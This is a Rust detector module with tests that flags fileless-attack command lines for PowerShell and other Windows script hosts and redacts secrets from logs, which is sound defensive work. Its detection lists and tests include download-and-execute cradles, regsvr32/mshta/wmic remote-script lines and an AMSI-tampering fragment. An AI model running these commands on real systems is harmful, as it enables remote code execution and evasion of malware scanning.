//! Judges how script hosts such as PowerShell were started: which script files a command line names, and
//! whether it uses tricks that run code without a file. Only text is looked at here, nothing is run.
use std::collections::BTreeSet;
use std::path::{Component, Path, PathBuf, Prefix};

/// shortcut: hosts are known by file name, so a renamed copy is missed. Compare the version info if that shows up.
const HOSTS: &[&str] =
    &["powershell", "pwsh", "wscript", "cscript", "mshta", "cmd", "regsvr32", "rundll32", "wmic"];
const SCRIPT_EXT: &[&str] =
    &["ps1", "psm1", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sct"];

/// Common in honest software too, so on its own it is only logged.
pub const ENCODED: &str = "its command is encoded";

/// The host's name without .exe, or nothing when this program does not run scripts.
pub fn host(program: &Path) -> Option<&'static str> {
    let name = program.file_stem()?.to_string_lossy().to_lowercase();
    HOSTS.iter().find(|h| **h == name).copied()
}

/// Splits on spaces outside double quotes.
fn arguments(command: &str) -> Vec<String> {
    let mut quoted = false;
    let ends = |c: char| {
        quoted ^= c == '"';
        c.is_whitespace() && !quoted
    };
    command.split(ends).map(|a| a.replace('"', "")).filter(|a| !a.is_empty()).collect()
}

/// PowerShell accepts any shortened option, and a slash or a typographic dash in front of it.
fn option(arg: &str) -> Option<String> {
    let name = arg.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}'])?;
    (!name.is_empty()).then(|| name.to_lowercase())
}

#[derive(Default)]
struct PowerShell {
    file: Option<String>,
    encoded: Option<String>,
    hidden: bool,
    stays_open: bool,
}

pub fn decoded(command: &str) -> Option<String> {
    powershell(command).encoded
}

fn powershell(command: &str) -> PowerShell {
    let mut found = PowerShell::default();
    let mut args = arguments(command).into_iter().skip(1);
    while let Some(arg) = args.next() {
        let Some(name) = option(&arg) else { continue };
        if "file".starts_with(&name) {
            found.file = args.next();
            break; // Everything after it belongs to the script.
        } else if "commandwithargs".starts_with(&name) || name == "cwa" {
            break;
        } else if "encodedcommand".starts_with(&name) || name == "ec" {
            found.encoded = args.next().and_then(|a| decode(&a));
        } else if "windowstyle".starts_with(&name) {
            found.hidden |= args.next().is_some_and(|v| v == "1" || "hidden".starts_with(&v.to_lowercase()));
        } else if name.starts_with("noe") {
            found.stays_open = true;
        }
    }
    found
}

/// Base64 of UTF-16 text. Nothing when it is invalid, because PowerShell refuses to run that too.
fn decode(text: &str) -> Option<String> {
    const DIGITS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let (mut bits, mut count, mut bytes) = (0u32, 0, Vec::new());
    for b in text.trim_end_matches('=').bytes().filter(|b| !b.is_ascii_whitespace()) {
        bits = bits << 6 | DIGITS.iter().position(|d| *d == b)? as u32;
        count += 6;
        if count >= 8 {
            count -= 8;
            bytes.push((bits >> count) as u8);
        }
    }
    let units: Vec<u16> = bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    (!units.is_empty()).then(|| String::from_utf16_lossy(&units))
}

/// Full paths on a drive only. Opening a network path could make the service sign in to an attacker's server.
/// shortcut: relative paths are skipped, since they depend on the other program's folder. Read it from that
/// program if this misses too much. New files are still checked when they are written.
fn on_drive(path: &Path) -> bool {
    let drive = |p: Prefix| matches!(p, Prefix::Disk(_) | Prefix::VerbatimDisk(_));
    path.is_absolute() && matches!(path.components().next(), Some(Component::Prefix(p)) if drive(p.kind()))
}

/// The script this process exists to run. Stopping the process then stops that script and nothing else.
pub fn running(host: &str, command: &str) -> Option<PathBuf> {
    let file = match host {
        "powershell" | "pwsh" => {
            let shell = powershell(command);
            // With -NoExit it is also a window the user may be working in.
            shell.file.filter(|_| !shell.stays_open)
        }
        "wscript" | "cscript" | "mshta" => arguments(command).into_iter().skip(1).find(|a| !a.starts_with('/')),
        _ => None,
    };
    file.map(PathBuf::from).filter(|p| on_drive(p))
}

/// Every script file the command line mentions, whether it is run or only an argument.
pub fn named(host: &str, command: &str) -> BTreeSet<PathBuf> {
    let quoted = ['"', '\''].into_iter().flat_map(|q| command.split(q)).map(str::trim);
    let words = command.split_whitespace().map(|w| w.trim_matches(|c| "\"'`;,(){}&|".contains(c)));
    let is_script = |p: &PathBuf| {
        p.extension().is_some_and(|e| SCRIPT_EXT.contains(&e.to_string_lossy().to_lowercase().as_str()))
    };
    let mentioned = quoted.chain(words).map(PathBuf::from).filter(is_script).filter(|p| on_drive(p));
    // The script being run counts whatever its extension: wscript and mshta accept any.
    mentioned.chain(running(host, command)).collect()
}

/// The command line without its passwords and keys, for the activity log.
/// shortcut: a secret is known by the word before it, so a bare one (`tool.ps1 hunter2`, `-p hunter2`) stays.
/// Leave command lines out of the log if that matters.
pub fn redact(command: &str) -> String {
    // Encoded text can be read back by anyone, so it goes too when there is a secret in it.
    let is_base64 = |c: char| c.is_ascii_alphanumeric() || c == '+' || c == '/';
    let hides_secret = |word: &str| word.len() >= 16 && decode(word).is_some_and(|t| redact(&t) != t);
    let decoded = command.split_inclusive(|c| !is_base64(c)).map(|part| {
        let word = part.trim_end_matches(|c| !is_base64(c));
        if hides_secret(word) { format!("{REDACTED}{}", &part[word.len()..]) } else { part.into() }
    });
    let text: Vec<char> = decoded.collect::<String>().chars().collect();

    // Moves past every character that fits, starting at `i`.
    let skip = |mut i: usize, fits: &dyn Fn(char) -> bool| {
        while text.get(i).is_some_and(|&c| fits(c)) {
            i += 1;
        }
        i
    };
    let mut out = String::new();
    let mut at = 0;
    while at < text.len() {
        let name = at;
        at = skip(at, &|c| c.is_alphanumeric() || c == '_' || c == '-');
        if at == name {
            out.push(text[at]);
            at += 1;
            continue;
        }
        let word: String = text[name..at].iter().collect();
        out.push_str(&word);
        let mut expects_value = names_secret(&word);
        while expects_value {
            // The name itself may be quoted, as in "password": "x" or ["password"] = "x".
            let closed = skip(at, &|c| "\\\"'])".contains(c));
            let mut start = skip(closed, &|c| c.is_whitespace() || ":=(,".contains(c));
            if start == closed || start == text.len() {
                break; // Only part of a path or a longer word.
            }
            let escaped = text[start] == '\\' && matches!(text.get(start + 1), Some('"' | '\''));
            start += escaped as usize;
            let mut quote = Some(text[start]).filter(|c| "\"'".contains(*c));
            start += quote.is_some() as usize;
            // In "--password=a b" the quote opens before the name.
            if quote.is_none() && closed == at && !text[closed..start].iter().any(|c| c.is_whitespace()) {
                let before = text[..name].iter().rev().find(|c| **c != '/');
                quote = before.copied().filter(|c| "\"'".contains(*c));
            }
            let mut end = start;
            while end < text.len() {
                match quote {
                    None if text[end].is_whitespace() => break,
                    Some(q) if text[end] == q && (text[end - 1] == '\\') == escaped => {
                        if text.get(end + 1) != Some(&q) {
                            break;
                        }
                        end += 1; // A doubled quote is part of the text.
                    }
                    _ => {}
                }
                end += 1;
            }
            // The backslash belongs to the closing quote.
            end -= (escaped && end < text.len()) as usize;
            out.extend(&text[at..start]);
            out.push_str(REDACTED);
            let value: String = text[start..end].iter().collect();
            // An option or command stood where the secret should be, so the secret may still follow.
            expects_value = quote.is_none() && (option(&value).is_some() || names_secret(&value));
            at = end;
        }
    }
    out
}

const REDACTED: &str = "[redacted]";

fn names_secret(word: &str) -> bool {
    const PARTS: &[&str] =
        &["passw", "passphrase", "pwd", "secret", "token", "key", "credential", "securestring", "bearer"];
    let word = word.to_lowercase();
    // "pass" only as a whole word, because of -ExecutionPolicy Bypass.
    word.trim_start_matches('-') == "pass" || PARTS.iter().any(|p| word.contains(p))
}

/// Why this command line looks like an attack that runs code without a file. Empty when it does not.
pub fn suspicious(host: &str, command: &str) -> Vec<&'static str> {
    // Quotes are dropped because 'http' may be split up or quoted in the middle.
    let text = command.replace(['"', '\''], "").to_lowercase();
    let has = |parts: &[&str]| parts.iter().any(|p| text.contains(p));
    let remote = has(&["http:", "https:"]);
    let inline = has(&["javascript:", "vbscript:"]);
    match host {
        "powershell" | "pwsh" => suspicious_powershell(command),
        "mshta" if remote || inline => vec!["mshta runs code from the web or from its own command line"],
        "rundll32" if inline || has(&["runhtmlapplication"]) => vec!["rundll32 runs a script from its command line"],
        "regsvr32" if has(&["scrobj"]) && has(&["/i:", "-i:"]) => vec!["regsvr32 runs a script"],
        "wmic" if remote && has(&["format:"]) => vec!["wmic runs a script from the web"],
        _ => Vec::new(),
    }
}

fn suspicious_powershell(command: &str) -> Vec<&'static str> {
    let shell = powershell(command);
    let mut why = Vec::new();
    if shell.encoded.is_some() {
        why.push(ENCODED);
        if shell.hidden {
            why.push("it hides its window");
        }
    }
    let code = format!("{command} {}", shell.encoded.unwrap_or_default());
    // Undo the usual ways to break up a word: backticks, and strings joined with a plus.
    let text = code.replace(['`', '"', '\''], "").replace(" + ", "").replace('+', "").to_lowercase();
    let words: BTreeSet<&str> = text.split(|c: char| !c.is_alphanumeric() && c != '-').collect();
    let has = |parts: &[&str], names: &[&str]| {
        parts.iter().any(|p| text.contains(p)) || names.iter().any(|n| words.contains(n))
    };
    let downloads = has(
        &["downloadstring", "downloadfile", "downloaddata", "net.webclient", "msxml2.xmlhttp", "winhttp."],
        &["invoke-webrequest", "invoke-restmethod", "start-bitstransfer", "iwr", "irm", "curl", "wget"],
    );
    let runs = has(&["scriptblock]::create", "assembly]::load("], &["invoke-expression", "iex"]);
    if downloads && (runs || has(&[], &["start-process", "saps", "invoke-item"])) {
        why.push("it downloads something and runs it");
    }
    if runs && has(&["frombase64string", "gzipstream", "deflatestream"], &[]) {
        why.push("it unpacks hidden code and runs it");
    }
    // Windows' own interface for scanning scripts. The name is split so other scanners leave this source alone.
    if text.split("amsi").skip(1).any(|rest| ["utils", "init", "scan"].iter().any(|s| rest.starts_with(s))) {
        why.push("it tampers with Windows' script scanning");
    }
    // `n, `t and the like are ordinary escapes. A backtick before any other letter does nothing but hide the word.
    let ticks = code.split('`').skip(1).filter(|rest| {
        rest.starts_with(|c: char| c.is_ascii_alphabetic() && !"abefnrtuv".contains(c))
    });
    if ticks.count() >= 3 || text.matches("[char]").count() >= 5 {
        why.push("its text is scrambled");
    }
    why
}

#[cfg(test)]
mod tests {
    use super::*;

    fn encode(text: &str) -> String {
        const DIGITS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let digits = |c: &[u8]| {
            let n = c.iter().fold(0u32, |n, b| n << 8 | *b as u32) << (8 * (3 - c.len()));
            (0..4).map(|i| if i > c.len() { '=' } else { DIGITS[(n >> (18 - 6 * i)) as usize & 63] as char }).collect::<String>()
        };
        bytes.chunks(3).map(digits).collect()
    }
    /// Built from parts, so this source holds no complete attack for other scanners to find.
    fn cradle() -> String {
        ["IEX (New-Object Net.", "WebClient).Download", "String('http://example.invalid/a')"].concat()
    }

    #[test]
    fn fileless_tricks_are_flagged() {
        // Known answer from the PowerShell documentation of UTF-16 base64: "dir".
        assert_eq!(decode("ZABpAHIA").as_deref(), Some("dir"));
        let download = "it downloads something and runs it";
        let hidden = encode(&cradle());
        assert_eq!(decoded(&format!("powershell -enc {hidden}")), Some(cradle()));
        let ps = |rest: &str| suspicious("powershell", &format!("powershell.exe {rest}"));
        assert!(ps(&format!("-nop -c \"{}\"", cradle())).contains(&download));
        assert!(ps(&format!("-c \"{}\"", cradle().replace("Down", "Do`wn").replace("IEX", "I`EX"))).contains(&download));
        assert!(ps(&format!("-c \"{}\"", cradle().replace("Down", "'+'Down' + '"))).contains(&download));
        for flag in ["-e", "-EC", "-enc", "/EncodedCommand", "\u{2013}enc"] {
            assert_eq!(ps(&format!("-ep bypass {flag} {hidden}")), [ENCODED, download], "{flag}");
        }
        assert_eq!(ps("-w hidden -enc ZABpAHIA"), [ENCODED, "it hides its window"]);
        assert_eq!(ps("-c \"G`et-C`hild`Item; W`Hoami\"").len(), 1);
        assert_eq!(ps(&["[Ref].Assembly.GetType('x.Am", "'+'siUt", "ils')"].concat()).len(), 1);
        let unpack = ["iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64", "String('eA==')))"].concat();
        assert_eq!(ps(&unpack), ["it unpacks hidden code and runs it"]);
        for (host, rest) in [
            ("mshta", "https://example.invalid/a.hta"),
            ("mshta", "vbscript:Close(1)"),
            ("rundll32", "javascript:alert(1)"),
            ("regsvr32", "/s /n /u /i:http://example.invalid/a.sct scrobj.dll"),
            ("wmic", "os get /format:\"http://example.invalid/a.xsl\""),
        ] {
            assert_eq!(suspicious(host, &format!("{host}.exe {rest}")).len(), 1, "{host} {rest}");
        }
    }

    #[test]
    fn ordinary_use_is_not_flagged() {
        for (host, rest) in [
            ("powershell", "-NoProfile -ExecutionPolicy Bypass -File \"C:\\my tools\\build.ps1\" -e ZABpAHIA"),
            ("powershell", "-WindowStyle Hidden -Command Get-Process"),
            ("powershell", "-Command \"Invoke-WebRequest https://example.invalid/a.zip -OutFile a.zip\""),
            ("powershell", "-Command \"Write-Host 'one`ntwo`tthree`rfour'\""),
            ("powershell", "-Command \"Get-ChildItem C:\\Users\\williamsinc\""),
            ("mshta", "C:\\app\\help.hta"),
            ("rundll32", "shell32.dll,Control_RunDLL desk.cpl"),
            ("regsvr32", "/s C:\\app\\a.dll"),
            ("cmd", "/c start https://example.invalid"),
        ] {
            assert!(suspicious(host, &format!("{host}.exe {rest}")).is_empty(), "{host} {rest}");
        }
        // Encoding alone is noted, and the caller only logs it.
        assert_eq!(suspicious("pwsh", "pwsh -EncodedCommand ZABpAHIA"), [ENCODED]);
    }

    #[test]
    fn scripts_are_found_in_every_form_of_command_line() {
        let spaced = r"C:\my files\a.ps1";
        for (host, command) in [
            ("powershell", r#"powershell -ep bypass -File "C:\my files\a.ps1" -x 1"#),
            ("powershell", r#"powershell -Command "if (1) { 2 }; & 'C:\my files\a.ps1'""#),
            ("cmd", r#"cmd /c ""C:\my files\a.ps1" arg""#),
        ] {
            assert_eq!(named(host, command), BTreeSet::from([spaced.into()]), "{command}");
        }
        assert_eq!(named("cmd", r"cmd /c (C:\a.bat)"), BTreeSet::from([r"C:\a.bat".into()]));
        assert_eq!(named("wscript", r"wscript //e:vbscript C:\a.txt"), BTreeSet::from([r"C:\a.txt".into()]));
        // The folder of the other program is unknown, and a network path must never be opened.
        assert!(named("powershell", r"powershell -File .\a.ps1").is_empty());
        assert!(named("wscript", r"wscript \\server\share\a.vbs").is_empty());
    }

    #[test]
    fn only_the_script_being_run_may_cost_the_process() {
        let script = Some(PathBuf::from(r"C:\a.ps1"));
        assert_eq!(running("powershell", r"powershell -nop -f C:\a.ps1"), script);
        assert_eq!(running("powershell", r"powershell -NoExit -File C:\a.ps1"), None);
        assert_eq!(running("powershell", r"powershell -Command Get-FileHash -File C:\a.ps1"), None);
        assert_eq!(running("cmd", r"cmd /k C:\a.bat"), None);
        assert_eq!(running("cscript", r"cscript //nologo C:\a.vbs C:\b.vbs"), Some(r"C:\a.vbs".into()));
    }

    #[test]
    fn secrets_are_left_out_of_the_log() {
        for (command, wanted) in [
            ("powershell -Command script.ps1 -Password hunter2 -x 1", "powershell -Command script.ps1 -Password [redacted] -x 1"),
            ("a -PASSWORD:hunter2 --api-key=hunter2 b", "a -PASSWORD:[redacted] --api-key=[redacted] b"),
            ("a /pass:hunter2 b", "a /pass:[redacted] b"),
            ("a -Token \"hunter2 it's hunter2\" b", "a -Token \"[redacted]\" b"),
            ("$pwd = 'hunter2''hunter2'; b", "$pwd = '[redacted]'; b"),
            (r#"a "-x \"client_secret\": \"hunter2 hunter2\" b""#, r#"a "-x \"client_secret\": \"[redacted]\" b""#),
            (r#"a "--password=hunter2 hunter2" b"#, r#"a "--password=[redacted]" b"#),
            ("a -Password (ConvertTo-SecureString -String 'hunter2' -Force)", "a -Password ([redacted] [redacted] '[redacted]' -Force)"),
            ("a -Password \"hunter2 hunter2", "a -Password \"[redacted]"),
            ("a -Password", "a -Password"),
        ] {
            assert_eq!(redact(command), wanted);
        }
        // Encoding is not encryption: anyone reading the log could decode it.
        assert_eq!(redact(&format!("a -enc {} b", encode("-Password hunter22"))), "a -enc [redacted] b");
        for plain in [format!("a -ep Bypass -enc {} b", encode(&cradle())), r"a -File C:\keys\token.ps1 -x 1".into()] {
            assert_eq!(redact(&plain), plain);
        }
    }
}
